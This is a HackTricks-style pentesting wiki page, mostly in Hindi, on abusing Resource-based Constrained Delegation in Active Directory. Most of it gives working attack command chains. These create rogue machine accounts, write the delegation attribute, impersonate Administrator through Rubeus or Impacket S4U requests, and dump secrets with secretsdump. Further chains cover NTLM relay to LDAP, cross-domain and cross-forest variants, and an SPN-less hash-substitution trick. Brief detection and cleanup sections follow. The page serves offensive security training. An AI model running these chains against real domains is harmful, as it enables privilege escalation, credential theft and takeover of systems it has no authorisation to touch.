# Resource-based Constrained Delegation

{{#include ../../banners/hacktricks-training.md}}


## Resource-based Constrained Delegation की मूल बातें

Resource-based constrained delegation (RBCD), [constrained delegation](constrained-delegation.md) के समान है, लेकिन trust की दिशा उलटी होती है। पारंपरिक constrained delegation में दर्ज होता है कि कोई principal किन services को delegate कर सकता है; RBCD में **target resource** पर यह दर्ज होता है कि कौन-से principals उस resource पर users का impersonation कर सकते हैं।<sup>[[12]](#references)</sup>

Target object के _**msDS-AllowedToActOnBehalfOfOtherIdentity**_ attribute में एक security descriptor होता है, जो उन principals की पहचान करता है जिन्हें उस resource पर अन्य identities की ओर से कार्य करने की अनुमति है।

एक और अहम अंतर यह है कि **machine account** (`GenericAll`, `GenericWrite`, `WriteDacl`, `WriteProperty` और ऐसे ही अधिकार) पर पर्याप्त **write permissions** रखने वाला principal _**msDS-AllowedToActOnBehalfOfOtherIdentity**_ सेट कर सकता है। पारंपरिक constrained delegation को कॉन्फ़िगर करने के लिए आम तौर पर अधिक privileged administrative access की आवश्यकता होती है।<sup>[[1]](#references)</sup>

अधिक सटीक रूप से, classic constrained-delegation settings को बदलने के लिए आम तौर पर domain controller पर `SeEnableDelegationPrivilege` की आवश्यकता होती है—यह अधिकार आम तौर पर अत्यधिक privileged administrators के पास होता है। RBCD में निर्णय target object के security descriptor पर निर्भर करता है, इसलिए संबंधित computer-object property पर write access होना, उस user right के बिना भी, पर्याप्त हो सकता है।<sup>[[1]](#references)[[2]](#references)</sup>

### नई अवधारणाएँ

`userAccountControl` में **`TrustedToAuthForDelegation`** flag को अक्सर **S4U2Self** की prerequisite बताया जाता है, लेकिन यह पूरी बात नहीं है।\
SPN वाले service principal को यह flag न होने पर भी S4U2Self का अनुरोध करने की अनुमति है। `TrustedToAuthForDelegation` होने पर लौटाया गया service ticket **forwardable** होता है; इसके बिना, ticket आम तौर पर **non-forwardable** होता है।<sup>[[5]](#references)</sup>

पारंपरिक constrained delegation, S4U2Proxy step में **non-forwardable TGS** को अस्वीकार करता है। RBCD इस S4U2Self ticket को स्वीकार कर सकता है, यदि target का security descriptor अनुरोध करने वाली service को अनुमति देता हो।<sup>[[1]](#references)[[2]](#references)[[16]](#references)</sup>

### Attack की संरचना

> यदि आपके पास किसी **computer account** पर **write-equivalent privileges** हैं, तो आप उस machine पर privileged access प्राप्त कर सकते हैं।

मान लें कि attacker के पास पहले से **victim computer object पर write-equivalent privileges** हैं।

1. Attacker **SPN** वाले account से समझौता करता है या **ऐसा account बनाता है** ("Service A")। डिफ़ॉल्ट रूप से, authenticated domain user अधिकतम 10 computer objects बना सकता है; यह सीमा **_MachineAccountQuota_** से नियंत्रित होती है। Computer object अपने आप उपयोगी SPNs उपलब्ध कराता है।
2. Attacker, victim computer (ServiceB) पर अपने WRITE privilege का **दुरुपयोग** करके **resource-based constrained delegation कॉन्फ़िगर करता है**, जिससे ServiceA उस victim computer (ServiceB) के विरुद्ध किसी भी user का impersonation कर सके।
3. Attacker, Service A से Service B तक ऐसे user के लिए **पूर्ण S4U attack** (S4U2Self और S4U2Proxy) करने के लिए Rubeus का उपयोग करता है **जिसे Service B पर privileged access प्राप्त है**।
   1. S4U2Self (compromised या बनाए गए SPN account से): **Administrator को Service A के सामने प्रस्तुत करने वाला TGS** अनुरोध करें (non-forwardable)।
   2. S4U2Proxy: उस **non-forwardable TGS** का उपयोग करके **victim host** के लिए **Administrator** को प्रस्तुत करने वाला service ticket अनुरोध करें।
   3. इस RBCD flow में non-forwardable ticket फिर भी काम कर सकता है, क्योंकि target resource के security descriptor में Service A को अनुमति दी गई है।
4. Attacker **pass-the-ticket** कर सकता है और user का **impersonate** करके **victim ServiceB तक access** प्राप्त कर सकता है।<sup>[[1]](#references)</sup>

`MachineAccountQuota=0` computer बनाने का डिफ़ॉल्ट रास्ता बंद करता है, लेकिन target computer object पर write rights या किसी मौजूदा account पर नियंत्रण को नहीं हटाता। बिना SPN वाले किसी नियंत्रित सामान्य user को कभी-कभी delegating principal के रूप में [SPN-less U2U method](#spn-less-cross-domain--cross-forest-rbcd) के ज़रिए इस्तेमाल किया जा सकता है, एक ही domain के भीतर भी। इस रास्ते के लिए फिर भी प्रभावी RBCD write right, delegating user के credentials पर नियंत्रण, ऐसा impersonated identity जिसे delegate किया जा सके, Kerberos encryption का अनुकूल व्यवहार, और account को बाधित करने वाला NT-hash परिवर्तन आवश्यक हैं। इन्हें अलग-अलग prerequisites मानें; केवल खाली RBCD attribute या zero quota से न तो सफलता सिद्ध होती है, न सुरक्षा।

मौजूदा RBCD descriptor में delegating computer के बजाय **group** का नाम भी हो सकता है। यदि आपके नियंत्रण में SPN वाला computer account है और आप उसे उस group में जोड़ सकते हैं, तो नई membership target computer के RBCD attribute को बदले बिना delegation का रास्ता उपलब्ध करा सकती है। इस निष्कर्ष पर पहुँचने से पहले group के प्रभावी membership-write ACL (deny ACEs सहित), nested membership और token refresh, descriptor trustee SID, impersonated account पर delegation restrictions, और target service SPN की जाँच करें।

Domain का _**MachineAccountQuota**_ जाँचने के लिए आप इसका उपयोग कर सकते हैं:

```bash
Get-DomainObject -Identity "dc=domain,dc=local" -Domain domain.local | select MachineAccountQuota
```

## हमला

### Computer Object बनाना

आप **[powermad](https://github.com/Kevin-Robertson/Powermad):**<sup>[[3]](#references)[[4]](#references)</sup> का उपयोग करके domain के अंदर एक Computer Object बना सकते हैं।

```bash
import-module powermad
New-MachineAccount -MachineAccount SERVICEA -Password $(ConvertTo-SecureString '123456' -AsPlainText -Force) -Verbose

# Check if created
Get-DomainComputer SERVICEA
```

### Resource-based Constrained Delegation को कॉन्फ़िगर करना

**Active Directory PowerShell module का उपयोग करके**<sup>[[4]](#references)</sup>

```bash
Set-ADComputer $targetComputer -PrincipalsAllowedToDelegateToAccount SERVICEA$ #Assign delegation privileges
Get-ADComputer $targetComputer -Properties PrincipalsAllowedToDelegateToAccount #Check that it worked
```

**powerview का उपयोग करके**<sup>[[3]](#references)</sup>

```bash
$ComputerSid = Get-DomainComputer FAKECOMPUTER -Properties objectsid | Select -Expand objectsid
$SD = New-Object Security.AccessControl.RawSecurityDescriptor -ArgumentList "O:BAD:(A;;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;$ComputerSid)"
$SDBytes = New-Object byte[] ($SD.BinaryLength)
$SD.GetBinaryForm($SDBytes, 0)
Get-DomainComputer $targetComputer | Set-DomainObject -Set @{'msds-allowedtoactonbehalfofotheridentity'=$SDBytes}

#Check that it worked
Get-DomainComputer $targetComputer -Properties 'msds-allowedtoactonbehalfofotheridentity'

msds-allowedtoactonbehalfofotheridentity
----------------------------------------
{1, 0, 4, 128...}
```

### एक पूर्ण S4U attack करना (Windows/Rubeus)

सबसे पहले, हमने password `123456` के साथ नया Computer object बनाया था, इसलिए हमें उस password का hash चाहिए:<sup>[[3]](#references)[[4]](#references)</sup>

```bash
.\Rubeus.exe hash /password:123456 /user:FAKECOMPUTER$ /domain:domain.local
```

यह उस account के RC4 और AES hashes प्रिंट करेगा।\
अब हमला किया जा सकता है:<sup>[[3]](#references)[[4]](#references)</sup>

```bash
rubeus.exe s4u /user:FAKECOMPUTER$ /aes256:<aes256 hash> /aes128:<aes128 hash> /rc4:<rc4 hash> /impersonateuser:administrator /msdsspn:cifs/victim.domain.local /domain:domain.local /ptt
```

आप Rubeus के `/altservice` पैरामीटर का उपयोग करके, केवल एक बार अनुरोध करके अधिक सेवाओं के लिए अधिक tickets जनरेट कर सकते हैं:

```bash
rubeus.exe s4u /user:FAKECOMPUTER$ /aes256:<AES 256 hash> /impersonateuser:administrator /msdsspn:cifs/victim.domain.local /altservice:krbtgt,cifs,host,http,winrm,RPCSS,wsman,ldap /domain:domain.local /ptt
```

> [!CAUTION]
> Users को **"Account is sensitive and cannot be delegated."** के रूप में चिह्नित किया जा सकता है। यदि यह flag enabled है, तो इस delegation flow के ज़रिए account का impersonation नहीं किया जा सकता। BloodHound analysis के दौरान यह property दिखाता है।

### Linux tooling: Impacket के साथ end-to-end RBCD (2024+)

यदि आप Linux से काम करते हैं, तो official Impacket tools का उपयोग करके पूरी RBCD chain पूरी कर सकते हैं:<sup>[[6]](#references)[[7]](#references)</sup>

```bash
# 1) Create attacker-controlled machine account (respects MachineAccountQuota)
impacket-addcomputer -computer-name 'FAKE01$' -computer-pass 'P@ss123' -dc-ip 192.168.56.10 'domain.local/jdoe:Summer2025!'

# 2) Grant RBCD on the target computer to FAKE01$
#    -action write appends/sets the security descriptor for msDS-AllowedToActOnBehalfOfOtherIdentity
impacket-rbcd -delegate-to 'VICTIM$' -delegate-from 'FAKE01$' -dc-ip 192.168.56.10 -action write 'domain.local/jdoe:Summer2025!'

# 3) Request an impersonation ticket (S4U2Self+S4U2Proxy) for a privileged user against the victim service
impacket-getST -spn cifs/victim.domain.local -impersonate Administrator -dc-ip 192.168.56.10 'domain.local/FAKE01$:P@ss123'

# 4) Use the ticket (ccache) against the target service
export KRB5CCNAME=$(pwd)/Administrator.ccache
# Example: dump local secrets via Kerberos (no NTLM)
impacket-secretsdump -k -no-pass Administrator@victim.domain.local
```

नोट्स
- यदि LDAP signing/LDAPS लागू है, तो `impacket-rbcd -use-ldaps ...` का उपयोग करें।
- AES keys को प्राथमिकता दें; कई आधुनिक domains में RC4 प्रतिबंधित है। Impacket और Rubeus, दोनों AES-only flows को support करते हैं।
- कुछ tools के लिए Impacket `sname` ("AnySPN") को rewrite कर सकता है, लेकिन जब भी संभव हो, सही SPN प्राप्त करें (जैसे, CIFS/LDAP/HTTP/HOST/MSSQLSvc)।

### SPN-less Kerberos-only delegator के लिए Reflective RBCD

एक compromised user जिसके पास **`msDS-AllowedToDelegateTo` है, लेकिन SPN या `TrustedToAuthForDelegation` नहीं है**, वह साधारण S4U2Self के ज़रिए [Kerberos-only constrained delegation](constrained-delegation.md#protocol-transition-vs-kerberos-only-constrained-delegation) के लिए आवश्यक forwardable evidence ticket नहीं बना सकता।<sup>[[1]](#references)[[18]](#references)</sup> यदि वह user अपने **ही** AD object पर RBCD लिख सकता है, तो attacker-controlled SPN-bearing account पहले *user को* delegate कर सकता है।<sup>[[1]](#references)[[18]](#references)</sup> इस RBCD hop से impersonated user के लिए SPN-less account को एक forwardable ticket मिलता है, जो compromised account की classic delegation allow-list में मौजूद SPN के लिए दूसरे S4U2Proxy का evidence बन जाता है।<sup>[[18]](#references)[[19]](#references)</sup>

पहले SPN-less hop के लिए, helper account की S4U2Proxy request में **U2U** का उपयोग करना आवश्यक है: `enc-tkt-in-skey` से KDC, SPN key खोजने के बजाय, ticket को delegator की TGT session key से encrypt करता है।<sup>[[18]](#references)[[19]](#references)</sup> KDC को `PA-PAC-OPTIONS` में RBCD bit, delegator का TGT और S4U2Self evidence ticket भी चाहिए।<sup>[[18]](#references)[[20]](#references)</sup> लेखक के Impacket `getST.py` fork में इस request के लिए `-nospn` और `-tgt` जोड़े गए हैं; `-nospn`/`-tgt` support upstream Impacket PR #2324 में है, इसलिए यह न मानें कि stock `getST.py` इस चरण को support करता है—इसके बजाय linked fork का उपयोग करें।<sup>[[18]](#references)[[20]](#references)</sup>

इस उदाहरण में माना गया है कि `svc_web` compromised है, अपने RBCD attribute को लिख सकता है और उसे `host/dc01.corp.local` को delegate करने की अनुमति है। यह भी माना गया है कि SPN-bearing helper बनाया जा सकता है, RC4 की अनुमति है और चुना गया `Administrator` delegable है। Compromised account के NT hash से **RC4 TGT** का अनुरोध करें। लेखक के fork से **पहला** `getST.py` चलाएँ; `describeTicket.py` के output की जाँच करें और नीचे उसकी **RC4 TGT session key** डालें। आखिरी `getST.py` stock Impacket हो सकता है। NT hash बदलने से **पहले** TGT का अनुरोध करें; यह बदलाव service account को तब तक बाधित करेगा, जब तक उसका password reset नहीं किया जाता।<sup>[[17]](#references)[[18]](#references)[[19]](#references)[[20]](#references)</sup>

```bash
pypykatz crypto nt 'OldPass!'
getTGT.py -hashes ':<CURRENT_NT_HASH>' 'corp.local/svc_web' -dc-ip 10.0.0.10
describeTicket.py svc_web.ccache
addcomputer.py -computer-name 'HELPER$' -computer-pass 'HelperPass!' -dc-ip 10.0.0.10 'corp.local/svc_web:OldPass!'
rbcd.py -delegate-from 'HELPER$' -delegate-to svc_web -action write -dc-ip 10.0.0.10 'corp.local/svc_web:OldPass!'
changepasswd.py 'corp.local/svc_web:OldPass!@10.0.0.10' -newhashes ':<RC4_TGT_SESSION_KEY>'
python3 ./getST.py -u2u -impersonate Administrator -nospn svc_web -tgt svc_web.ccache -dc-ip 10.0.0.10 'corp.local/HELPER$:HelperPass!'
KRB5CCNAME=svc_web.ccache impacket-getST -impersonate Administrator -spn host/dc01.corp.local -additional-ticket 'Administrator@svc_web@CORP.LOCAL.ccache' -k -no-pass -dc-ip 10.0.0.10 'corp.local/svc_web'
```

[SPN-less RBCD route below](#spn-less-cross-domain--cross-forest-rbcd) के विपरीत, इस chain में SPN-less account को **RBCD target और फिर classic KCD delegator** के रूप में इस्तेमाल किया जाता है। इसके लिए अब भी एक अन्य controlled account चाहिए, जिसमें SPN हो। यदि `MachineAccountQuota=0` है, तो पहले से controlled SPN account नए computer की जगह इस्तेमाल किया जा सकता है; केवल quota शून्य होने से यह रास्ता बंद नहीं होता।<sup>[[18]](#references)[[19]](#references)</sup>

## Cross-domain और cross-forest RBCD

यदि आपके नियंत्रण वाला **delegating principal**, **resource computer** से **अलग domain** (या **अलग forest**) में है, तो यह abuse अब भी **RBCD** ही है, लेकिन ticket flow अब सामान्य single-domain `S4U2Self -> S4U2Proxy` वाला नहीं रहता।

### Cross-domain RBCD: foreign principal को SID से configure करना

जब आप **अलग domain** से `msDS-AllowedToActOnBehalfOfOtherIdentity` सेट करते हैं, तो target domain LDAP में foreign machine/user को **नाम से resolve करना संभव नहीं हो सकता**। ऐसी स्थिति में, delegation entry को उसके sAMAccountName/UPN के बजाय foreign principal के **SID** का उपयोग करके configure करें।

यह `ntlmrelayx.py` से LDAP पर NTLM relay करते समय विशेष रूप से प्रासंगिक है:<sup>[[9]](#references)</sup>

```bash
sudo ntlmrelayx.py -smb2support -t ldap://192.168.90.217 \
  --no-dump --no-da --no-validate-privs \
  --delegate-access \
  --escalate-user S-1-5-21-3104832133-133926542-3798009529-1106 \
  --sid
```

Notes:
- `--sid` `ntlmrelayx.py` को `--escalate-user` को SID के रूप में मानने के लिए कहता है, जो तब आवश्यक है जब delegating account target domain से बाहरी हो।
- भले ही tool `User not found in LDAP` दिखाए, delegation write फिर भी सफल हो सकता है, क्योंकि security descriptor में foreign SID सीधे store होता है।

### Cross-domain RBCD: cross-realm S4U sequence

Foreign principal के `msDS-AllowedToActOnBehalfOfOtherIdentity` में शामिल होने के बाद, cross-domain flow इस तरह काम करता है:<sup>[[9]](#references)[[13]](#references)</sup>

1. Delegating principal के अपने domain से उसका **TGT** प्राप्त करें।
2. `krbtgt/<target-domain>` के लिए **referral TGT** माँगें।
3. Target-domain DC पर impersonated user के लिए **cross-realm S4U2Self referral** माँगें।
4. Delegator domain में उस user के लिए वास्तविक **S4U2Self** ticket माँगें।
5. Target domain के लिए referral ticket पाने हेतु delegator domain में **S4U2Proxy** करें।
6. `cifs/host.target`, `host/host.target` आदि के लिए service ticket पाने हेतु target-domain DC पर अंतिम **S4U2Proxy** करें।

इसीलिए stock Linux tooling अक्सर cross-domain RBCD में विफल हो जाता है:<sup>[[9]](#references)</sup>
- `TGS-REQ` में इस्तेमाल किए गए TGT के realm से request **realm** अलग हो सकता है
- chain में **independent S4U2Proxy steps** की आवश्यकता होती है, केवल `S4U2Self` या उसके तुरंत बाद एक ही `S4U2Proxy` की नहीं

### Linux से Cross-domain RBCD

Synacktiv ने Impacket `getST.py` का एक implementation प्रकाशित किया, जो दोनों KDC को स्पष्ट रूप से handle करके Linux से cross-realm sequence को दोहराता है:<sup>[[9]](#references)[[11]](#references)</sup>

```bash
python3 ./getST.py dev.asgard.local/rbcd_test\$:R[...]5 -k \
  -dc-ip 192.168.90.131 \
  -targetdc 192.168.90.217 \
  -targetdomain asgard.local \
  -impersonate thor_adm \
  -spn cifs/workstation.asgard.local

KRB5CCNAME=thor_adm@cifs_workstation.asgard.local@ASGARD.LOCAL.ccache \
  ./smbclient.py "asgard.local/thor_adm@workstation.asgard.local" \
  -k -no-pass -dc-ip 192.168.90.217
```

व्यावहारिक रूप से, नए arguments ये हैं:
- `-dc-ip`: **delegating** domain का DC
- `-targetdomain`: **resource computer** का domain
- `-targetdc`: **resource** domain का DC

### Cross-forest RBCD की सीमाएँ

Cross-forest RBCD की एक महत्वपूर्ण सीमा है: **impersonated user, delegating principal वाले forest का ही होना चाहिए**। दूसरे शब्दों में, अगर आपका नियंत्रित machine account `valhalla.local` में है और target resource `asgard.local` में है, तो आम तौर पर आप RBCD के ज़रिए उस resource पर मनमाने `asgard.local` users का impersonate **नहीं कर सकते**।<sup>[[9]](#references)</sup>

यह तब भी exploit किया जा सकता है, जब:
- **delegating forest** का user दूसरे forest के resource host पर **local admin** हो (या उसके पास अन्य विशेषाधिकार हों)
- trust आवश्यक authentication path की अनुमति देता हो और target computer के security descriptor में foreign SID स्वीकार किया जाता हो

### Cross-forest RBCD protocol की विशेषताएँ

Cross-forest RBCD केवल “cross-domain के साथ trust” नहीं है। देखे गए flow में दो विशेषताएँ शामिल हैं, जिन्हें आम tools ऐतिहासिक रूप से चूक जाते हैं:<sup>[[9]](#references)</sup>

1. एक अतिरिक्त **S4U2Proxy** request, जो **`PA-PAC-OPTIONS=branch-aware`** सेट करती है
2. अंतिम service ticket, जो अन्य etypes मांगे जाने पर भी **RC4** का उपयोग करके लौटाया जा सकता है

व्यावहारिक flow यह है:

1. Forest A में delegating principal के लिए TGT प्राप्त करें।
2. Forest A में impersonated user के लिए **S4U2Self** request करें।
3. Forest A में **S4U2Proxy** request करके forest B के लिए referral TGT प्राप्त करें।
4. Forest A में दूसरी **S4U2Proxy** request भेजें। इसमें S4U2Self ticket को additional ticket के रूप में **शामिल न करें**, लेकिन forest B के लिए एक और referral TGT प्राप्त करने हेतु `branch-aware` सक्षम करें।
5. वैकल्पिक रूप से, forest B में delegating principal के लिए एक सामान्य service ticket request करें (अंतिम abuse के लिए इस ticket की आवश्यकता नहीं है)।
6. Target SPN पर impersonated forest-A user के लिए forest B में अंतिम **S4U2Proxy** ticket request करने हेतु steps 3 और 4 के referral tickets का उपयोग करें।

### Linux से Cross-forest RBCD

वही Synacktiv Impacket branch इस logic के लिए `-forest` switch जोड़ती है:<sup>[[9]](#references)[[11]](#references)</sup>

```bash
python3 ./getST.py -spn 'cifs/workstation.asgard.local' \
  -impersonate 'v_thor' \
  -dc-ip VALHALLA.local \
  valhalla.local/'desktop$' \
  -targetdc ASGARD.local \
  -targetdomain asgard.local \
  -aesKey 4[...]f \
  -forest
```

### Recursive multi-domain RBCD (3+ domains)

**multi-domain forests** में, **S4U2Self** और **S4U2Proxy** दोनों एक referral के बाद रुकने के बजाय **recursive** हो सकते हैं:

- **Recursive S4U2Self**: पहला `S4U2Self`, **impersonated user के domain** को भेजा जाता है; फिर parent/child के बीच के hops में `krbtgt/<REALM>` के लिए सामान्य `TGS-REQ` referrals का उपयोग होता है, और **अंतिम `S4U2Self`**, **delegating principal के अपने domain** में भेजा जाता है।
- इसका अर्थ है कि किसी machine account के लिए **केवल TGT रखना** ही, उसी forest के दूसरे domain के **admin की impersonation** करने और `cifs/host`, `host/host`, `wsman/host` आदि का अनुरोध करने के लिए पर्याप्त हो सकता है।
- **Recursive S4U2Proxy** भी उसी तरह trust chain का अनुसरण करता है: अगले `krbtgt/<REALM>` referral का अनुरोध करते समय बीच के hops पिछले ticket को TGT के रूप में दोबारा इस्तेमाल करते हैं, और केवल आखिरी hop अंतिम service ticket लौटाता है।<sup>[[10]](#references)</sup>

इसी forest का एक व्यावहारिक उदाहरण है:

```bash
KRB5CCNAME=MIN-FRPERSO-01\$.ccache getST.py 'minus.sub.frperso.local/MIN-FRPERSO-01$' -k -no-pass \
  -impersonate Administrator@frperso.local -self \
  -altservice cifs/min-frperso-01.minus.sub.frperso.local

KRB5CCNAME=Administrator@frperso.local@cifs_min-frperso-01.minus.sub.frperso.local@MINUS.SUB.FRPERSO.LOCAL.ccache \
  smbclient.py frperso.local/Administrator@min-frperso-01.minus.sub.frperso.local -k -no-pass
```

### SPN-less cross-domain / cross-forest RBCD

अगर **delegating principal ऐसा user है जिसके पास SPN नहीं है**, तो आखिरी recursive `S4U2Self` **`KDC_ERR_S_PRINCIPAL_UNKNOWN`** के साथ fail हो जाता है। इसका workaround है कि **सिर्फ़ आखिरी hop को `S4U2Self+U2U` के रूप में दोबारा आज़माएँ**।<sup>[[10]](#references)</sup>

इस abuse chain का संक्षिप्त रूप:

1. **NT hash** से authenticate करें, ताकि KDC को **RC4-HMAC (etype 23)** इस्तेमाल करने की ओर धकेला जा सके।
2. पहले **`-self -u2u`** का अनुरोध करें और उस ticket को बाद वाले proxy step से अलग रखें।
3. `describeTicket.py` से **TGT session key** निकालें।
4. `changepasswd.py -newhashes <session_key>` का इस्तेमाल करके user के **NT hash** को उस **session key** से बदलें।
5. अलग **`-proxy`** अनुरोध के दौरान `S4U2Self+U2U` ticket को **`-additional-ticket`** के रूप में दोबारा इस्तेमाल करें।

```bash
getST.py sub.frperso.local/Administrator -hashes ':<nthash>' \
  -impersonate Administrator@frperso.local -self -u2u
describeTicket.py Administrator.ccache
changepasswd.py sub.frperso.local/Administrator@sub-frperso-01.sub.frperso.local \
  -hashes ':<nthash>' -newhashes <tgt_session_key>
KRB5CCNAME=Administrator.ccache getST.py sub.frperso.local/Administrator -k -no-pass \
  -impersonate Administrator@frperso.local -proxy -proxydomain frpublic.local \
  -spn cifs/frpublic-01.frpublic.local -additional-ticket '<u2u_ticket.ccache>'
```

Operational caveats:

- जब **पहला trusted hop पहले से ही एक दूसरा forest हो**, तो native Windows behavior से मेल खाने के लिए **branch-aware** algorithm (`getST.py ... -forest`) को प्राथमिकता दें। अगर foreign forest chain में **बाद में** ही आता है, तो non-branch-aware recursive flow फिर भी काम कर सकता है।<sup>[[9]](#references)</sup>
- हाल के **Windows Server 2022/2025** DCs पर, RC4 deprecation के कारण forced RC4 विफल हो सकता है और **`KDC_ERR_ETYPE_NOSUPP`** मिल सकता है; इससे **SPN-less RBCD** असंभव हो सकता है, भले ही classic SPN-backed RBCD AES के साथ काम करता हो।<sup>[[15]](#references)</sup>
- उपयोगकर्ता का hash/password बदलने से **पहले `S4U2Self+U2U` चलाएँ**: `SamrChangePasswordUser` खाते की Kerberos AES keys को **दोबारा compute नहीं** करता, इसलिए पहले password बदलने से बाद के ticket requests विफल हो सकते हैं।<sup>[[14]](#references)</sup>
- Impersonated account को अब भी **delegable** होना चाहिए: **Protected Users** और **`NOT_DELEGATED`** / **"Account is sensitive and cannot be delegated"** वाले खाते इस chain को रोकते हैं।

## Detection / hardening notes

- Domains/forests के पार RBCD paths अब भी आमतौर पर **ACL abuse** या **relay-to-LDAP** के ज़रिए बनाए जाते हैं। आम setup paths को रोकने के लिए DCs पर **LDAP signing** और **LDAP channel binding** लागू करें।
- जाँचें कि computer objects पर `msDS-AllowedToActOnBehalfOfOtherIdentity` लिखने की अनुमति किसे है और संग्रहीत SIDs को resolve करें, जिनमें **foreign security principals** भी शामिल हैं।
- Trust-heavy environments में **Selective Authentication**, **SID filtering**, और यह जाँचें कि क्या foreign forest के उपयोगकर्ताओं के पास resource hosts पर **local admin** अधिकार हैं।

### Accessing

आखिरी command line **पूरा S4U attack करेगी और Administrator से victim host तक का TGS memory में inject करेगी**।\
इस उदाहरण में Administrator से **CIFS** service के लिए TGS माँगा गया था, इसलिए आप **C$** को access कर पाएँगे:

```bash
ls \\victim.domain.local\C$
```

### अलग-अलग service tickets का दुरुपयोग

[**यहाँ उपलब्ध service tickets के बारे में जानें**](silver-ticket.md#available-services).

## गणना, ऑडिट और सफ़ाई

### RBCD कॉन्फ़िगर किए गए कंप्यूटरों की गणना करें

PowerShell (SIDs को resolve करने के लिए SD को decode करना):

```powershell
# List all computers with msDS-AllowedToActOnBehalfOfOtherIdentity set and resolve principals
Import-Module ActiveDirectory
Get-ADComputer -Filter * -Properties msDS-AllowedToActOnBehalfOfOtherIdentity |
  Where-Object { $_."msDS-AllowedToActOnBehalfOfOtherIdentity" } |
  ForEach-Object {
    $raw = $_."msDS-AllowedToActOnBehalfOfOtherIdentity"
    $sd  = New-Object Security.AccessControl.RawSecurityDescriptor -ArgumentList $raw, 0
    $sd.DiscretionaryAcl | ForEach-Object {
      $sid  = $_.SecurityIdentifier
      try { $name = $sid.Translate([System.Security.Principal.NTAccount]) } catch { $name = $sid.Value }
      [PSCustomObject]@{ Computer=$_.ObjectDN; Principal=$name; SID=$sid.Value; Rights=$_.AccessMask }
    }
  }
```

Impacket (एक ही command से पढ़ें या flush करें):

```bash
# Read who can delegate to VICTIM
impacket-rbcd -delegate-to 'VICTIM$' -action read 'domain.local/jdoe:Summer2025!'
```

### क्लीनअप / RBCD रीसेट

- PowerShell (attribute साफ़ करें):

```powershell
Set-ADComputer $targetComputer -Clear 'msDS-AllowedToActOnBehalfOfOtherIdentity'
# Or using the friendly property
Set-ADComputer $targetComputer -PrincipalsAllowedToDelegateToAccount $null
```

- Impacket:

```bash
# Remove a specific principal from the SD
impacket-rbcd -delegate-to 'VICTIM$' -delegate-from 'FAKE01$' -action remove 'domain.local/jdoe:Summer2025!'
# Or flush the whole list
impacket-rbcd -delegate-to 'VICTIM$' -action flush 'domain.local/jdoe:Summer2025!'
```

## Kerberos Errors

- **`KDC_ERR_ETYPE_NOTSUPP`**: इसका मतलब है कि Kerberos को DES या RC4 का इस्तेमाल न करने के लिए कॉन्फ़िगर किया गया है और आप केवल RC4 hash दे रहे हैं। Rubeus को कम-से-कम AES256 hash दें (या उसे RC4, AES128 और AES256 hashes दें)। उदाहरण: `[Rubeus.Program]::MainString("s4u /user:FAKECOMPUTER /aes256:CC648CF0F809EE1AA25C52E963AC0487E87AC32B1F71ACC5304C73BF566268DA /aes128:5FC3D06ED6E8EA2C9BB9CC301EA37AD4 /rc4:EF266C6B963C0BB683941032008AD47F /impersonateuser:Administrator /msdsspn:CIFS/M3DC.M3C.LOCAL /ptt".split())`
- सामान्य user के लिए `-self` के दौरान **`KDC_ERR_S_PRINCIPAL_UNKNOWN`**: संभव है कि delegating principal के पास **SPN न हो**। सामान्य `S4U2Self` के बजाय **`S4U2Self+U2U`** का इस्तेमाल करके **आखिरी hop** दोबारा आज़माएँ।<sup>[[10]](#references)</sup>
- **SPN-less RBCD** के दौरान **`KDC_ERR_ETYPE_NOSUPP`**: हाल के DC, `S4U2Self+U2U` + session-key-substitution ट्रिक के लिए ज़रूरी forced **RC4-HMAC** path को अस्वीकार कर सकते हैं। इसके बजाय AES के साथ एक classic **SPN-backed** RBCD path आज़माएँ।<sup>[[10]](#references)[[15]](#references)</sup>
- **`KRB_AP_ERR_SKEW`**: इसका मतलब है कि मौजूदा computer का समय DC के समय से अलग है और Kerberos ठीक से काम नहीं कर रहा है।
- **`preauth_failed`**: इसका मतलब है कि दिया गया username और hashes login के लिए काम नहीं कर रहे हैं। हो सकता है कि hashes बनाते समय आप username में "$" लगाना भूल गए हों (`.\Rubeus.exe hash /password:123456 /user:FAKECOMPUTER$ /domain:domain.local`)
- S4U2Proxy के दौरान **`KDC_ERR_BADOPTION`**: impersonated account की delegation restrictions, evidence ticket का forwardable flag और यह जाँचें कि classic KCD या target का RBCD descriptor इस hop को authorize करता है या नहीं। यह **KDC delegation-policy error** है, यह जाँच नहीं कि target service चल रही है या user को application-level access है। अगर target SPN registered नहीं है, तो आम तौर पर **`KDC_ERR_S_PRINCIPAL_UNKNOWN`** मिलता है।<sup>[[21]](#references)[[22]](#references)</sup>

## Notes, relays और alternatives

- LDAP filtered होने पर आप AD Web Services (ADWS) के ज़रिए भी RBCD SD लिख सकते हैं। देखें:


{{#ref}}
adws-enumeration.md
{{#endref}}

- Kerberos relay chains अक्सर एक ही step में local SYSTEM पाने के लिए RBCD पर खत्म होती हैं। व्यावहारिक end-to-end उदाहरण देखें:


{{#ref}}
../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md
{{#endref}}

- अगर LDAP signing/channel binding **disabled** हैं और आप machine account बना सकते हैं, तो **KrbRelayUp** जैसे tools coerced Kerberos auth को LDAP पर relay कर सकते हैं, target computer object पर आपके machine account के लिए `msDS-AllowedToActOnBehalfOfOtherIdentity` सेट कर सकते हैं और off-host से S4U के ज़रिए तुरंत **Administrator** का impersonation कर सकते हैं।<sup>[[8]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [कुत्ते को दुम हिलाना: Active Directory पर हमला करने के लिए Resource-Based Constrained Delegation का दुरुपयोग](https://eladshamir.com/2019/01/28/Wagging-the-Dog.html)
- [2] [Delegation पर एक और बात – harmj0y](https://blog.harmj0y.net/redteaming/another-word-on-delegation/)
- [3] [Kerberos Resource-based Constrained Delegation: Computer Object Takeover](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/resource-based-constrained-delegation-ad-computer-object-take-over-and-privilged-code-execution#modifying-target-computers-ad-object)
- [4] [Netwrix – Resource-Based Constrained Delegation का दुरुपयोग](https://netwrix.com/en/resources/blog/resource-based-constrained-delegation-abuse/)
- [5] [Kerberosity Killed the Domain: एक Offensive Kerberos Overview](https://posts.specterops.io/kerberosity-killed-the-domain-an-offensive-kerberos-overview-eb04b1402c61)
- [6] [Impacket rbcd.py (आधिकारिक)](https://github.com/fortra/impacket/blob/master/examples/rbcd.py)
- [7] [हाल के syntax के साथ Linux की त्वरित cheatsheet](https://tldrbins.github.io/rbcd/)
